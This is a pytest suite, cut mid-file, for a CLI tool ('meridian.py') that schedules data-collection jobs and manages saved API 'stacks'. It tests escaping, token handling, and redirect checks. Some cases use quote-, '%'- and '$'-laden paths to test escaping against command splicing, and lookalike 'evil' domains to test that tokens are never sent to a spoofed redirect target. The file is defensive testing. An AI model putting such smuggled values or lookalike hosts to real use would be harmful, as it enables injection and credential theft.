          ex.find("t:Command", ns).text, '"%s"' % py)
    check("the arguments round-trip through Windows quoting, trailing backslash included",
          ex.find("t:Arguments", ns).text, subprocess.list2cmdline(args))
    check("daily is a daily trigger",
          root.find("t:Triggers/t:CalendarTrigger/t:ScheduleByDay/t:DaysInterval", ns).text, "1")
    wk = ET.fromstring(m._task_xml("x", py, args, home, (9, 0), "MON", None,
                                   datetime.datetime(2026, 10, 2, 9, 0)).encode("utf-16"))
    check("weekly names the day", wk.find(
        "t:Triggers/t:CalendarTrigger/t:ScheduleByWeek/t:DaysOfWeek/t:Monday", ns) is not None, True)

    # --- the first run is never in the past -------------------------------------------------
    check("before the hour, the first run is today",
          m._next_start((9, 0), datetime.datetime(2026, 10, 1, 8, 0)).date(), datetime.date(2026, 10, 1))
    check("after it, tomorrow", m._next_start((9, 0), datetime.datetime(2026, 10, 1, 10, 0)).date(),
          datetime.date(2026, 10, 2))

    # --- macOS: parsed with plistlib, never written into LaunchAgents ------------------------
    pl = plistlib.loads(m._launchd_plist("lbl", "/usr/bin/python3", args[:7], "/Users/a b", (7, 5), "MON",
                                         "/Users/a b/.meridian/schedule/launchd.log").encode("utf-8"))
    check("paths are real arguments, never spliced into the shell string",
          pl["ProgramArguments"][3:6], ["sh", "/usr/bin/python3", args[0]])
    check("...and the wrapper execs them", pl["ProgramArguments"][2].endswith('exec "$@"'), True)
    check("weekday and time", pl["StartCalendarInterval"], {"Hour": 7, "Minute": 5, "Weekday": 1})
    check("logs stay out of /tmp (they carry PII)", "/tmp" in pl["StandardOutPath"], False)

    # --- systemd: specifiers and quotes escaped; a missed run fires later --------------------
    svc, timer = m._systemd_units("lbl", '/opt/py "3"/python3', ["/srv/a%b$c/meridian.py"] + args[1:7],
                                  (9, 0), None)
    check("ExecStart escapes quotes, % and $",
          [ln for ln in svc.splitlines() if ln.startswith("ExecStart=")][0].split(" ")[0:2],
          ['ExecStart="/opt/py', '\\"3\\"/python3"'])
    check("...including the script path", '"/srv/a%%b$$c/meridian.py"' in svc, True)
    check("the alert env file is optional", "EnvironmentFile=-%h/.meridian/schedule/alert.env" in svc, True)
    check("a missed run fires at the next boot", "Persistent=true" in timer, True)

    # --- cron: no MAILTO, % escaped, its own redirect ----------------------------------------
    line = m._cron_line("/usr/bin/python3", ["/srv/100%/meridian.py"] + args[1:7], (9, 0), None,
                        '"$HOME/.meridian/schedule/cron.log"')
    check("no MAILTO (it would silence the user's other jobs)", "MAILTO" in line, False)
    check("% is escaped, since cron reads it as a newline", "/srv/100\\%/meridian.py" in line, True)
    check("...and the line redirects its own output", ">> \"$HOME/.meridian/schedule/cron.log\" 2>&1" in line, True)
    check("minute and hour are in cron's order", line.split(" ")[:5], ["0", "9", "*", "*", "*"])

    # --- the full verb ----------------------------------------------------------------------
    d = _sched_home(m, monkeypatch, tmp_path)
    out = m.schedule_show("windows", "09:00", None, None, write=False)
    check("show writes nothing by default", (out["written"], os.path.isdir(os.path.join(d, "schedule"))),
          ([], False))
    check("the label is brand-neutral and per stack",
          (out["label"], "cyderes" in out["label"].lower()), ("meridiancs-snapshot-demo.example.com", False))
    cmd = out["command"][2:]
    check("the command a task will call parses", m.build_parser().parse_args(cmd).schedule_cmd, "run")
    check("...pinned to the active stack",
          m.build_parser().parse_args(cmd).expect_stack, "demo.example.com")
    out = m.schedule_show("windows", "09:00", None, None, write=True)
    raw = open(out["written"][0], "rb").read()
    check("Windows XML is written UTF-16, which schtasks requires", raw[:2], b"\xff\xfe")
    check("...under ~/.meridian/schedule", os.path.dirname(out["written"][0]), os.path.join(d, "schedule"))
    check("...and register reads that file", out["written"][0] in out["register"], True)
    check("...but nothing was registered", "not registered" in out["note"].lower(), True)
    out = m.schedule_show("macos", "09:00", "mon", None, write=True)
    check("a macOS plist is written beside the others, not into LaunchAgents",
          ("LaunchAgents" in out["written"][0], os.path.dirname(out["written"][0])),
          (False, os.path.join(d, "schedule")))
    check("...and registering is the explicit bootstrap step", "launchctl bootstrap" in out["register"], True)
    check("weekly is recorded as the cadence", (out["cadence"], out["weekday"]), ("weekly", "MON"))

    # --- what show refuses and warns about ---------------------------------------------------
    monkeypatch.setenv("MERIDIAN_API_TOKEN", "tok-env")
    try:
        m.schedule_show("linux")
        refused = None
    except m._ScheduleRefused as e:
        refused = str(e)
    check("a stack from env vars is refused (a scheduled job won't have them)",
          refused is not None and "environment variables" in refused, True)
    monkeypatch.delenv("MERIDIAN_API_TOKEN")
    monkeypatch.setenv("MERIDIAN_CA_BUNDLE", "/etc/proxy-root.pem")
    warns = m.schedule_show("linux").get("warnings") or []
    check("a CA bundle set only in the shell is warned about", any("MERIDIAN_CA_BUNDLE" in w for w in warns), True)
    _sched_home(m, monkeypatch, tmp_path, ca_bundle="/etc/proxy-root.pem")
    monkeypatch.setenv("MERIDIAN_CA_BUNDLE", "/etc/proxy-root.pem")
    warns = m.schedule_show("linux").get("warnings") or []
    check("...but not once config.json carries it", any("MERIDIAN_CA_BUNDLE" in w for w in warns), False)
    for bad in ("9", "25:00", "09:60"):
        try:
            m.schedule_show("linux", bad)
            ok = False
        except ValueError:
            ok = True
        check("--at %s is refused" % bad, ok, True)


def test_schedule_status(m, monkeypatch, tmp_path):
    """`stale` means the job stopped; `lastRunOk` means it ran and failed. A killed run can't write
    its own finished line, so a started line with none after it is the only evidence. No heartbeat at
    all is "not scheduled", never "ok"."""
    t = m._parse_utc("2026-10-02T09:00:00Z")     # a Friday
    run = lambda ts, ok=True, cad="daily", **kw: dict(  # noqa: E731
        {"event": "finished", "run": ts, "ts": ts, "ok": ok, "exit": 0 if ok else 1, "cadence": cad,
         "stack": "demo.example.com"}, **kw)
    fresh = m.heartbeat_summary([run("2026-10-02T09:00:00Z")], now=t + 3600)
    check("a run an hour ago is fresh and ok", (fresh["stale"], fresh["lastRunOk"]), (False, True))
    weekend = m.heartbeat_summary([run("2026-10-02T09:00:00Z")], now=m._parse_utc("2026-10-05T08:00:00Z"))
    check("a daily job that missed the weekend is not stale on Monday morning", weekend["stale"], False)
    gone = m.heartbeat_summary([run("2026-10-02T09:00:00Z")], now=t + 4 * 86400)
    check("four days without a daily run is stale", gone["stale"], True)
    weekly = m.heartbeat_summary([run("2026-10-02T09:00:00Z", cad="weekly")], now=t + 9 * 86400)
    check("a weekly job a week and two days on is not stale", weekly["stale"], False)
    unknown = m.heartbeat_summary([run("2026-10-02T09:00:00Z", cad=None)], now=t + 99 * 86400)
    check("no recorded cadence never claims stale", unknown["stale"], None)
    failed = m.heartbeat_summary([run("2026-10-02T09:00:00Z", ok=False, error="HTTP 401: token rejected")],
                                 now=t + 60)
    check("a failed run is fresh but not ok, with its reason",
          (failed["stale"], failed["lastRunOk"], failed.get("lastError")),
          (False, False, "HTTP 401: token rejected"))
    killed = m.heartbeat_summary([run("2026-10-01T09:00:00Z"),
                                  {"event": "started", "run": "k", "ts": "2026-10-02T09:00:00Z",
                                   "cadence": "daily", "stack": "demo.example.com"}], now=t + 7200)
    check("a start with no finish, past the time limit, is a killed run",
          (killed["killedRuns"], killed["lastRunOk"], "never finished" in killed.get("lastError", "")),
          (1, False, True))
    running = m.heartbeat_summary([{"event": "started", "run": "r", "ts": "2026-10-02T09:00:00Z",
                                    "cadence": "daily"}], now=t + 300)
    check("a start five minutes ago is still running, not killed",
          (running["running"], running["killedRuns"]), (True, 0))

    d = _sched_home(m, monkeypatch, tmp_path)
    none = m.collection_status()
    check("no heartbeat at all is 'not scheduled', with a note", (none["scheduled"], bool(none.get("note"))),
          (False, True))
    m._append_heartbeat("demo.example.com", run("2026-10-02T09:00:00Z"))
    m._append_heartbeat("other.example.com", run("2026-10-02T09:00:00Z", ok=False, refused=True,
                                                 stack="other.example.com"))
    st = m.collection_status()
    check("every job on the machine is listed, the inactive stack's too",
          sorted((j["stack"], j["activeStack"]) for j in st["jobs"]),
          [("demo.example.com", True), ("other.example.com", False)])
    check("...including that it is refusing",
          [j.get("lastRefused") for j in st["jobs"] if j["stack"] == "other.example.com"], [True])
    check("the lock sidecar is not read as a job", len(st["jobs"]), 2)
    check("heartbeats live in ~/.meridian", os.path.exists(os.path.join(d, "heartbeat.demo.example.com.jsonl")), True)


def test_schedule_stack_switch_warning(m, monkeypatch, tmp_path, capsys):
    """Pin + refuse means a scheduled job stops collecting the moment its stack stops being active.
    The switch is where that has to be said, not a gap found in a trend a month later."""
    d = _sched_home(m, monkeypatch, tmp_path)
    with open(os.path.join(d, "stacks.json"), "w", encoding="utf-8") as f:
        json.dump({"active": "demo", "stacks": {
            "demo": {"fqdn": "demo.example.com", "api_token": "tok-a"},
            "other": {"fqdn": "other.example.com", "api_token": "tok-b"}}}, f)
    monkeypatch.setattr(m, "diagnose_connection", lambda: {"state": "connected"})
    m._append_heartbeat("demo.example.com", {"event": "finished", "ok": True})

    class A:
        name = "other"
    m.cmd_stacks_switch(A())
    out = json.loads(capsys.readouterr().out)
    check("switching away from a scheduled stack warns", "demo.example.com" in out.get("scheduleWarning", ""), True)
    A.name = "demo"
    m.cmd_stacks_switch(A())
    out = json.loads(capsys.readouterr().out)
    check("switching to it (no job for the stack left) does not", "scheduleWarning" in out, False)


def test_schedule_collection_blocks(m, monkeypatch, tmp_path, capsys):
    """The outputs whose value depends on history say whether anything collects it. Before this, "start
    tracking X" registered a metric nothing ever measured, and the answer read as done. `connect`
    carries `scheduledCollection` only when a job needs a word, so a healthy machine pays nothing for
    it at session start."""
    import argparse as _ap
    d = _sched_home(m, monkeypatch, tmp_path)
    monkeypatch.setattr(m, "load_config", lambda: ("demo.example.com", "tok", None))
    none = m.collection_for()
    check("no job: not scheduled, with the fix named", (none["scheduled"], "schedule show" in none["hint"]),
          (False, True))
    check("...and no claim that a definition exists", "definitionWritten" in none, False)
    os.makedirs(os.path.join(d, "schedule"))
    open(os.path.join(d, "schedule", "meridiancs-snapshot-demo.example.com.xml"), "w").close()
    check("a written definition that never ran is said, so a second isn't offered",
          m.collection_for().get("definitionWritten"), True)
    m._append_heartbeat("demo.example.com", {"event": "finished", "run": "r", "ts": m._utc_iso(),
                                             "ok": True, "cadence": "daily", "stack": "demo.example.com"})
    got = m.collection_for()
    check("a job that ran: scheduled, fresh, ok", (got["scheduled"], got["stale"], got["lastRunOk"]),
          (True, False, True))

    # --- the verbs carry it ------------------------------------------------------------------
    monkeypatch.setattr(m, "add_metric", lambda *a, **k: ({"name": "kev"}, None))
    monkeypatch.setattr(m, "load_metrics", lambda: [{"name": "kev"}])
    m.cmd_metrics(_ap.Namespace(metrics_cmd="add", name="kev", label=None, table="asset", where=["x"],
                                smart_label=None, derived=False))
    check("metrics add says whether anything will measure it",
          json.loads(capsys.readouterr().out).get("collection", {}).get("scheduled"), True)
    monkeypatch.setattr(m, "add_alert", lambda *a, **k: ({"name": "r"}, None))
    monkeypatch.setattr(m, "load_alerts", lambda: [{"name": "r"}])
    m.cmd_alerts(_ap.Namespace(alerts_cmd="add", name="r", condition="coverage-regressed", metric=None,
                               value=None, include_degraded=False))
    check("...and so does alerts add", "collection" in json.loads(capsys.readouterr().out), True)
    m.cmd_trend(_ap.Namespace(since=None, metric=None, table=None, by=None, name_entities=False,
                              format=None, out=None, derive_where=None, derive_smart_label=None,
                              derive_label=None, derive_table="asset"))
    tr = json.loads(capsys.readouterr().out)
    check("a trend with no history says whether the wait will end",
          (tr.get("insufficientHistory"), "collection" in tr), (True, True))

    # --- connect: silent when healthy, one entry per job that needs a word -----------------------
    check("healthy jobs raise nothing at launch", m.schedule_issues(), None)
    m._append_heartbeat("other.example.com", {"event": "finished", "run": "x", "ts": m._utc_iso(),
                                              "ok": False, "exit": 1, "refused": True, "cadence": "daily",
                                              "error": "the active stack is demo.example.com",
                                              "stack": "other.example.com"})
    issues = m.schedule_issues()
    check("a refusing job on another stack is raised", [(i["stack"], i["issue"]) for i in issues],
          [("other.example.com", "refusing")])
    old = m._utc_iso(time.time() - 5 * 86400)
    m._append_heartbeat("demo.example.com", {"event": "finished", "run": "o", "ts": old, "ok": True,
                                             "cadence": "daily", "stack": "demo.example.com"})
    # Rewrite demo's heartbeat so its newest attempt is five days old.
    with open(m._heartbeat_path("demo.example.com"), "w", encoding="utf-8") as f:
        f.write(json.dumps({"event": "finished", "run": "o", "ts": old, "ok": True, "cadence": "daily",
                            "stack": "demo.example.com"}) + "\n")
    kinds = {i["stack"]: i["issue"] for i in m.schedule_issues()}
    check("a daily job silent for five days is raised as stopped", kinds.get("demo.example.com"), "stopped")
    monkeypatch.setattr(m, "diagnose_connection", lambda: {"state": "connected", "fqdn": "demo.example.com"})
    monkeypatch.setattr(m, "ldg_rebuild", lambda: {})
    monkeypatch.setattr(m, "attach_currency", lambda out, *a, **k: out)
    monkeypatch.setattr(m, "data_currency", lambda *a, **k: {})
    m.cmd_connect(_ap.Namespace(with_connectors=False))
    con = json.loads(capsys.readouterr().out)
    check("connect carries them", len(con.get("scheduledCollection") or []), 2)
    for n in os.listdir(d):
        if n.startswith("heartbeat."):
            os.remove(os.path.join(d, n))
    m.cmd_connect(_ap.Namespace(with_connectors=False))
    check("...and nothing at all when there is nothing to say",
          "scheduledCollection" in json.loads(capsys.readouterr().out), False)


def test_schedule_routing():
    """SKILL.md's routing to `schedule`, and the rules that travel with it -- the same both-directions
    contract as test_alert_routing. Routing is where the verb's failure modes become reachable from a
    question: registering a task nobody agreed to, offering a second job beside an unrun one, and
    letting a stopped job pass for a quiet week. SKILL.md is prose the model follows, so no behaviour
    test can notice one of those sentences going."""
    body = open(SKILL_MD, encoding="utf-8").read()
    flat = " ".join(body.split())
    check("the verb table routes setting one up", "`meridian.py schedule show`" in body, True)
    check("...and checking on one", "`meridian.py schedule status`" in body, True)
    check("a definition is shown and agreed before it is written or registered",
          "**Show the definition and get a yes before writing it (`--write`) or running its `register` "
          "command**" in flat, True)
    check("...because it is persistent configuration", "persistent configuration on the user's machine" in flat, True)
    check("the outputs that depend on history say whether anything collects", "`collection.scheduled`" in body, True)
    check("an unrun definition is not doubled", "`definitionWritten: true`" in body, True)
    check("pin + refuse is said to stack-switchers", "refuses while another is active" in flat, True)
    check("alerts need the job's environment, not the shell", "in the job's environment, not the shell" in flat, True)
    check("...and an exit 3 with notSentReason means a firing rule reached nobody", "`notSentReason`" in body, True)
    check("launch says when a job needs a word", "`scheduledCollection`" in body, True)
    check("...and nothing when none does", "then you say nothing about scheduling" in flat, True)
    check("...because a stopped job looks like a quiet week", "looks exactly like a quiet week" in flat, True)

    ref = os.path.join(os.path.dirname(HERE), "references", "scheduling.md")
    doc = " ".join(open(ref, encoding="utf-8").read().split()) if os.path.isfile(ref) else ""
    check("scheduling.md says nothing registers itself", "**Nothing registers itself.**" in doc, True)
    check("...documents pin + refuse", "## One job, one stack" in doc, True)
    check("...the exit codes", "exits **0** (ok), **1** (nothing written" in doc, True)
    check("...stale vs lastRunOk", ("**`stale`** means the job has stopped" in doc,
                                    "**`lastRunOk`** means the job ran and failed" in doc), (True, True))
    check("...and why cron gets no MAILTO", "does **not** set `MAILTO=\"\"`" in doc, True)


def test_stacks_rm(m, monkeypatch, capsys, tmp_path):
    """`stacks rm` used to leave the removed stack's token in config.json whenever that stack was
    active -- indefinitely, once no stacks remained -- while the registry named another stack as
    active, and it left every per-stack file behind. Caches now always go, history only on --purge,
    and config.json follows the registry."""
    tmp = tempfile.mkdtemp(dir=tmp_path)
    monkeypatch.setattr(m, "CFG_DIR", tmp)
    monkeypatch.setattr(m, "CFG_PATH", os.path.join(tmp, "config.json"))
    monkeypatch.setattr(m, "STACKS_PATH", os.path.join(tmp, "stacks.json"))
    monkeypatch.setattr(m, "_CFG_CACHE", None)
    for v in ("MERIDIAN_FQDN", "MERIDIAN_API_TOKEN", "MERIDIAN_ACTION_TOKEN"):
        monkeypatch.delenv(v, raising=False)

    def add(name, fqdn, token):
        class A:
            pass
        A.name, A.fqdn, A.token, A.action_token = name, fqdn, token, None
        m.cmd_stacks_add(A())
        capsys.readouterr()

    def rm(name, purge=False):
        class A:
            pass
        A.name, A.purge = name, purge
        m.cmd_stacks_rm(A())
        out = capsys.readouterr().out
        return json.loads(out), out

    def seed(fqdn, kinds):
        os.makedirs(os.path.join(tmp, "schedule"), exist_ok=True)
        names = [k % m._fqdn_slug(fqdn) for k in kinds]
        for n in names:
            with open(os.path.join(tmp, n), "w") as f:
                f.write("{}")
        return names

    def config():
        with open(m.CFG_PATH, encoding="utf-8-sig") as f:
            return json.load(f)

    def exists(n):
        return os.path.exists(os.path.join(tmp, n))

    # --- removing the ACTIVE stack while another remains ------------------------------------------
    add("alpha", "alpha.example.com", "tok-alpha-1111")
    add("beta", "beta.example.com", "tok-beta-2222")
    caches = seed("alpha.example.com", m.STACK_CACHE_FILES)
    history = seed("alpha.example.com", m.STACK_HISTORY_FILES)
    beta_files = seed("beta.example.com", m.STACK_CACHE_FILES + m.STACK_HISTORY_FILES)
    sched = m.SCHEDULE_LABEL_PREFIX + "alpha.example.com"
    seed("alpha.example.com", ("schedule/" + m.SCHEDULE_LABEL_PREFIX + "%s.xml",))
    check("alpha is active before removal", config().get("api_token"), "tok-alpha-1111")
    out, raw = rm("alpha")
    check("config.json follows the registry to the remaining stack", config().get("api_token"),
          "tok-beta-2222")
    check("...at its address", config().get("fqdn"), "beta.example.com")
    check("...and the removed token is gone from it",
          "tok-alpha" in open(m.CFG_PATH, encoding="utf-8").read(), False)
    check("the result says config.json switched", out["config"], "switched")
    check("...names the stack queries now go to", out["active"] == "beta" and "'beta'" in out["note"],
          True)
    check("no token appears in the output", "tok-alpha" in raw or "tok-beta" in raw, False)
    check("caches are always deleted", sorted(out["cachesDeleted"]), sorted(caches))
    check("...and gone from disk", [n for n in caches if exists(n)], [])
    check("history is kept without --purge", sorted(out["keptOnDisk"]), sorted(history))
    check("...and still on disk", all(exists(n) for n in history), True)
    check("...with a note on how to delete it and on the lost salt",
          "--purge" in out["note"] and "entity salt" in out["note"], True)
    check("the other stack's files are untouched", all(exists(n) for n in beta_files), True)
    check("a scheduled job for the stack is flagged", sched in out.get("scheduleWarning", ""), True)
    check("...with the command that unregisters it on this target",
          out.get("unregister"), m._schedule_unregister("windows", sched))
    check("schedule show and stacks rm build the same unregister command",
          m._schedule_unregister("windows", sched), "Unregister-ScheduledTask -TaskName '%s' "
          "-Confirm:$false" % sched)

    # --- removing the LAST stack, with --purge ----------------------------------------------------
    cfg = config()
    cfg["hand_set"] = "kept"   # a key the registry doesn't own
    m._private_write(m.CFG_PATH, cfg)
    out, raw = rm("beta", purge=True)
    cfg = config()
    check("the last stack's credentials are removed from config.json",
          [k for k in m._REGISTRY_CONFIG_KEYS if k in cfg], [])
    check("...keeping what was set by hand", cfg.get("hand_set"), "kept")
    check("the result says config.json was cleared", out["config"], "cleared")
    check("no stack is active", out["active"], None)
    check("--purge deletes the history", sorted(out["purged"]),
          sorted(k % "beta.example.com" for k in m.STACK_HISTORY_FILES))
    check("...from disk", [n for n in beta_files if exists(n)], [])
    check("connect now reports not_configured, not the removed stack",
          m.diagnose_connection()["state"], "not_configured")

    # --- two names for one address share files: --purge is refused before anything changes --------
    add("gamma", "gamma.example.com", "tok-gamma-3333")
    add("gamma2", "gamma.example.com", "tok-gamma-4444")
    shared = seed("gamma.example.com", m.STACK_CACHE_FILES + m.STACK_HISTORY_FILES)
    with pytest.raises(SystemExit):
        rm("gamma2", purge=True)
    capsys.readouterr()
    check("a refused purge leaves the registry alone", "gamma2" in m.load_stacks()["stacks"], True)
    check("...and every shared file", all(exists(n) for n in shared), True)
    out, _ = rm("gamma2")
    check("without --purge the other name's files are kept",
          all(exists(n) for n in shared) and "cachesDeleted" not in out, True)
    check("...and the note says why", "gamma" in out["note"] and "kept" in out["note"], True)
    check("config.json, which holds gamma's token, is unchanged", config().get("api_token"),
          "tok-gamma-3333")

    # --- removing a stack that isn't active doesn't touch config.json -------------------------------
    add("delta", "delta.example.com", "tok-delta-5555")
    out, _ = rm("delta")
    check("removing an inactive stack leaves config.json", (out["config"], config().get("api_token")),
          ("unchanged", "tok-gamma-3333"))

    # --- the old bug's leftover state: registry active elsewhere, config.json still the removed one --
    add("eps", "eps.example.com", "tok-eps-6666")
    m._private_write(m.CFG_PATH, {"fqdn": "eps.example.com", "api_token": "tok-eps-6666"})
    out, _ = rm("eps")
    check("config.json holding the removed stack's token is repaired",
          (out["config"], config().get("api_token")), ("switched", "tok-gamma-3333"))

    # SKILL.md is what makes the model relay this; no behaviour test notices a dropped rule.
    skill = skill_with("stacks.md")
    for rule in ("`rm` of the active stack makes another saved stack active: **say which** (`active`)",
                 "add `--purge` only when the user asks to delete them, after saying it can't be undone",
                 "Relay a `scheduleWarning` with its `unregister` command"):
        check("SKILL.md carries the stacks rm rule: %s" % rule[:40], rule in skill, True)


def test_stack_file_tables_cover_every_writer(m):
    """Every per-stack filename the skill builds must be in one of the two tables, or `stacks rm`
    silently leaves it behind -- the duplication that goes wrong without anyone noticing."""
    with open(MERIDIAN_PY, encoding="utf-8") as f:
        src = f.read()
    built = set(re.findall(r'"([A-Za-z_]+\.%s\.[a-z.]+)"', src))
    built |= set(re.findall(r'schedule/([A-Za-z_]+\.%s\.[a-z.]+)"', src))
    known = {k.rsplit("/", 1)[-1] for k in m.STACK_CACHE_FILES + m.STACK_HISTORY_FILES}
    check("found the templates at all", len(built) >= 10, True)
    check("every per-stack file is covered by stacks rm", sorted(built - known), [])
    check("cron's log template is the one the table names", "cron.%s.log" in built, True)


def test_stack_move_tables(m):
    """Every history file is either carried by `stacks move` or deliberately left with the job.
    A new kind of history added to STACK_HISTORY_FILES has to be decided here, or a move would leave
    it under the old address where nothing reads it."""
    job_owned = {"heartbeat.%s.jsonl", "heartbeat.%s.jsonl.lock", "schedule/launchd.%s.log",
                 "schedule/cron.%s.log"}
    check("every history file is moved or belongs to the scheduled job",
          sorted(set(m.STACK_HISTORY_FILES) - set(m.STACK_MOVED_FILES) - job_owned), [])
    check("nothing is moved that stacks rm doesn't know about",
          sorted(set(m.STACK_MOVED_FILES) - set(m.STACK_HISTORY_FILES)), [])


def test_successor_fqdn(m):
    """The lucidum.cloud -> meridian-cyderes.com mapping is the only thing that lets a redirect be
    recognised as the same stack, so its edges are pinned: a lookalike must not match."""
    for fqdn, want in (("acme.lucidum.cloud", "acme.meridian-cyderes.com"),
                       ("https://Company.lucidum.cloud/", "company.meridian-cyderes.com"),
                       ("acme.company.lucidum.cloud", "acme.company.meridian-cyderes.com"),
                       ("lucidum.cloud", None),
                       ("evil-lucidum.cloud", None),
                       ("acme.lucidum.cloud.evil.example", None),
                       ("acme.meridian-cyderes.com", None),
                       ("stack.example", None)):
        check("successor of %s" % fqdn, m.successor_fqdn(fqdn)[0], want)
    check("the retirement date travels with it", m.successor_fqdn("acme.lucidum.cloud")[1], "2026-12-05")


def _domain_env(m, monkeypatch, tmp_path):
    tmp = tempfile.mkdtemp(dir=tmp_path)
    monkeypatch.setattr(m, "CFG_DIR", tmp)
    monkeypatch.setattr(m, "CFG_PATH", os.path.join(tmp, "config.json"))
    monkeypatch.setattr(m, "STACKS_PATH", os.path.join(tmp, "stacks.json"))
    monkeypatch.setattr(m, "_CFG_CACHE", None)
    monkeypatch.setattr(m, "pace", lambda: None)
    monkeypatch.setattr(m, "_ssl_context", lambda: None)
    for v in ("MERIDIAN_FQDN", "MERIDIAN_API_TOKEN", "MERIDIAN_ACTION_TOKEN", "MERIDIAN_INSECURE_TLS"):
        monkeypatch.delenv(v, raising=False)
    return tmp


def _domain_add(m, capsys, name, fqdn, token):
    class A:
        pass
    A.name, A.fqdn, A.token, A.action_token = name, fqdn, token, None
    m.cmd_stacks_add(A())
    return json.loads(capsys.readouterr().out)


def test_stack_moved_state(m, monkeypatch, capsys, tmp_path):
    """acme.lucidum.cloud began answering with a 301 to acme.meridian-cyderes.com (2026-10-13), and
    connect reported it as a generic http_error whose advice was to retry. A redirect to the stack's
    own successor is now `stack_moved`, still without sending the token there."""
    _domain_env(m, monkeypatch, tmp_path)
    add = _domain_add(m, capsys, "acme", "acme.lucidum.cloud", "tok-acme-1111")
    check("stacks add on a retiring domain names the new address",
          (add.get("domainNotice") or {}).get("to"), "acme.meridian-cyderes.com")
    sent = []

    def moved(fqdn, key, ctx, method, endpoint, data, headers):
        sent.append(fqdn)
        return 301, "", "https://acme.meridian-cyderes.com" + endpoint, None

    monkeypatch.setattr(m, "_round_trip", moved)
    try:
        m.call("GET", "/CMDB/v2/system/metrics/data", retries=0)
        check("a redirect to the successor raises", False, True)
    except RuntimeError as e:
        check("...as a stack move", m.classify_connect_error(str(e)), ("stack_moved", None))
    check("the token never went to the new address", sent, ["acme.lucidum.cloud"])

    m._CFG_CACHE = None
    out = m.diagnose_connection()
    check("connect reports stack_moved", out["state"], "stack_moved")
    check("...naming the new address", out["domainMove"]["to"], "acme.meridian-cyderes.com")
    check("...with the command that moves this saved stack", out["domainMove"].get("move"),
          "python scripts/meridian.py stacks move acme --fqdn acme.meridian-cyderes.com")
    check("...and no advice to ask for a token", "Don't ask for a new token" in out["hint"], True)
    check("no token in the result", "tok-acme" in json.dumps(out), False)

    # A redirect anywhere else is still the plain refusal: only the successor is known to be the stack.
    monkeypatch.setattr(m, "_round_trip", lambda *a: (301, "", "https://acme.meridian-cyderes.com.evil.example/x", None))
    m._CFG_CACHE = None
    out = m.diagnose_connection()
    check("a lookalike redirect is not a stack move", out["state"], "http_error")
    check("...and offers no move", "domainMove" in out, False)

    # After retirement the old address won't answer at all; unreachable then suggests the move.
    def gone(*a):
        raise OSError("[Errno 11001] getaddrinfo failed")
    monkeypatch.setattr(m, "_round_trip", gone)
    monkeypatch.setattr(m.time, "sleep", lambda s: None)
    m._CFG_CACHE = None
    out = m.diagnose_connection()
    check("an unreachable retiring address stays unreachable", out["state"], "unreachable")
    check("...but its hint names the new address", "acme.meridian-cyderes.com" in out["hint"], True)
    check("...and carries the move", out["domainMove"].get("stack"), "acme")

    # Still working: connected, with a notice so the move happens before the date.
    monkeypatch.setattr(m, "_round_trip", lambda *a: (200, '{"assetCount": 5, "userCount": 2}', None, None))
    m._CFG_CACHE = None
    out = m.diagnose_connection()
    check("a working retiring address connects", out["state"], "connected")
    check("...with a domain notice", out["domainNotice"]["retires"], "2026-12-05")

    # A stack on any other domain hears nothing about it.
    _domain_add(m, capsys, "other", "other.example.com", "tok-other-2222")
    monkeypatch.setattr(m, "_round_trip", gone)
    class S:
        name = "other"
    m.cmd_stacks_switch(S())
    out = json.loads(capsys.readouterr().out)
    check("another domain's unreachable carries no move", "domainMove" in out, False)


def test_stacks_move(m, monkeypatch, capsys, tmp_path):
    """A plain `stacks add` with the new address would start every trend from nothing, because
    history files are keyed on the address. `stacks move` keeps the token and salt, carries the
    history, retires the scheduled job pinned to the old address, and checks the new address
    answers for the stack's token before any of it happens."""
    tmp = _domain_env(m, monkeypatch, tmp_path)
    _domain_add(m, capsys, "acme", "acme.lucidum.cloud", "tok-acme-1111")
    _domain_add(m, capsys, "beta", "beta.example.com", "tok-beta-2222")
    reg = m.load_stacks()
    reg["stacks"]["acme"]["entity_salt"] = "salt-acme"
    m.save_stacks(reg)
    m.mirror_active_to_config(reg)
    old, new = "acme.lucidum.cloud", "acme.meridian-cyderes.com"

    def write(name, text):
        os.makedirs(os.path.dirname(os.path.join(tmp, name)), exist_ok=True)
        with open(os.path.join(tmp, name), "w", encoding="utf-8") as f:
            f.write(text)

    for k in m.STACK_MOVED_FILES:
        write(k % old, "history:" + k)
    for k in m.STACK_CACHE_FILES:
        write(k % old, "{}")
    label = m.SCHEDULE_LABEL_PREFIX + old
    write("schedule/%s.xml" % label, "<Task/>")
    write("heartbeat.%s.jsonl" % old, json.dumps({"event": "finished", "run": "r1", "ok": True,
                                                  "ts": "2026-10-12T17:00:41Z", "stack": old,
                                                  "cadence": "daily"}) + "\n")

    def move(name, fqdn, any_fqdn=False):
        class A:
            pass
        A.name, A.fqdn, A.any_fqdn = name, fqdn, any_fqdn
        m.cmd_stacks_move(A())
        raw = capsys.readouterr().out
        return json.loads(raw), raw

    # --- the new address doesn't answer for this token: nothing changes ----------------------------
    probed = []
    monkeypatch.setattr(m, "_round_trip", lambda fq, k, c, meth, ep, d, h:
                        probed.append((fq, h.get("Authorization"))) or (401, '{"status":401}', None, None))
    out, raw = move("acme", new)
    check("a failed check does not move", out["moved"], False)
    check("...says why", out["state"], "auth_error")
    check("...and the registry still has the old address", m.load_stacks()["stacks"]["acme"]["fqdn"], old)
    check("...and the history is where it was", all(os.path.exists(os.path.join(tmp, k % old))
                                                     for k in m.STACK_MOVED_FILES), True)
    check("the check went to the new address with this stack's token", probed,
          [(new, "Bearer tok-acme-1111")])

    # --- refusals before any request ---------------------------------------------------------------
    for args, why in ((("acme", old), "same address"), (("acme", "beta.example.com", True), "address in use"),
                      (("nope", new), "unknown stack")):
        probed.clear()
        with pytest.raises(SystemExit):
            move(*args)
        capsys.readouterr()
        check("refused (%s) without a request" % why, probed, [])
    write("snapshots.%s.jsonl" % "clash.example.com", "x")
    probed.clear()
    with pytest.raises(SystemExit):
        move("beta", "clash.example.com", any_fqdn=True)
    check("refused onto an address that already has history", "merging" in capsys.readouterr().err, True)

    # --- the move -----------------------------------------------------------------------------------
    probed.clear()
    monkeypatch.setattr(m, "_round_trip", lambda fq, k, c, meth, ep, d, h:
                        probed.append(fq) or (200, '{"assetCount": 5, "userCount": 2}', None, None))
    out, raw = move("acme", new)
    check("moved", out["moved"], True)
    check("checked the new address first", probed, [new])
    entry = m.load_stacks()["stacks"]["acme"]
    check("the registry has the new address", entry["fqdn"], new)
    check("...the same token", m.reveal_token(m.stored_token(entry, "api_token")), "tok-acme-1111")
    check("...and the same salt", entry.get("entity_salt"), "salt-acme")
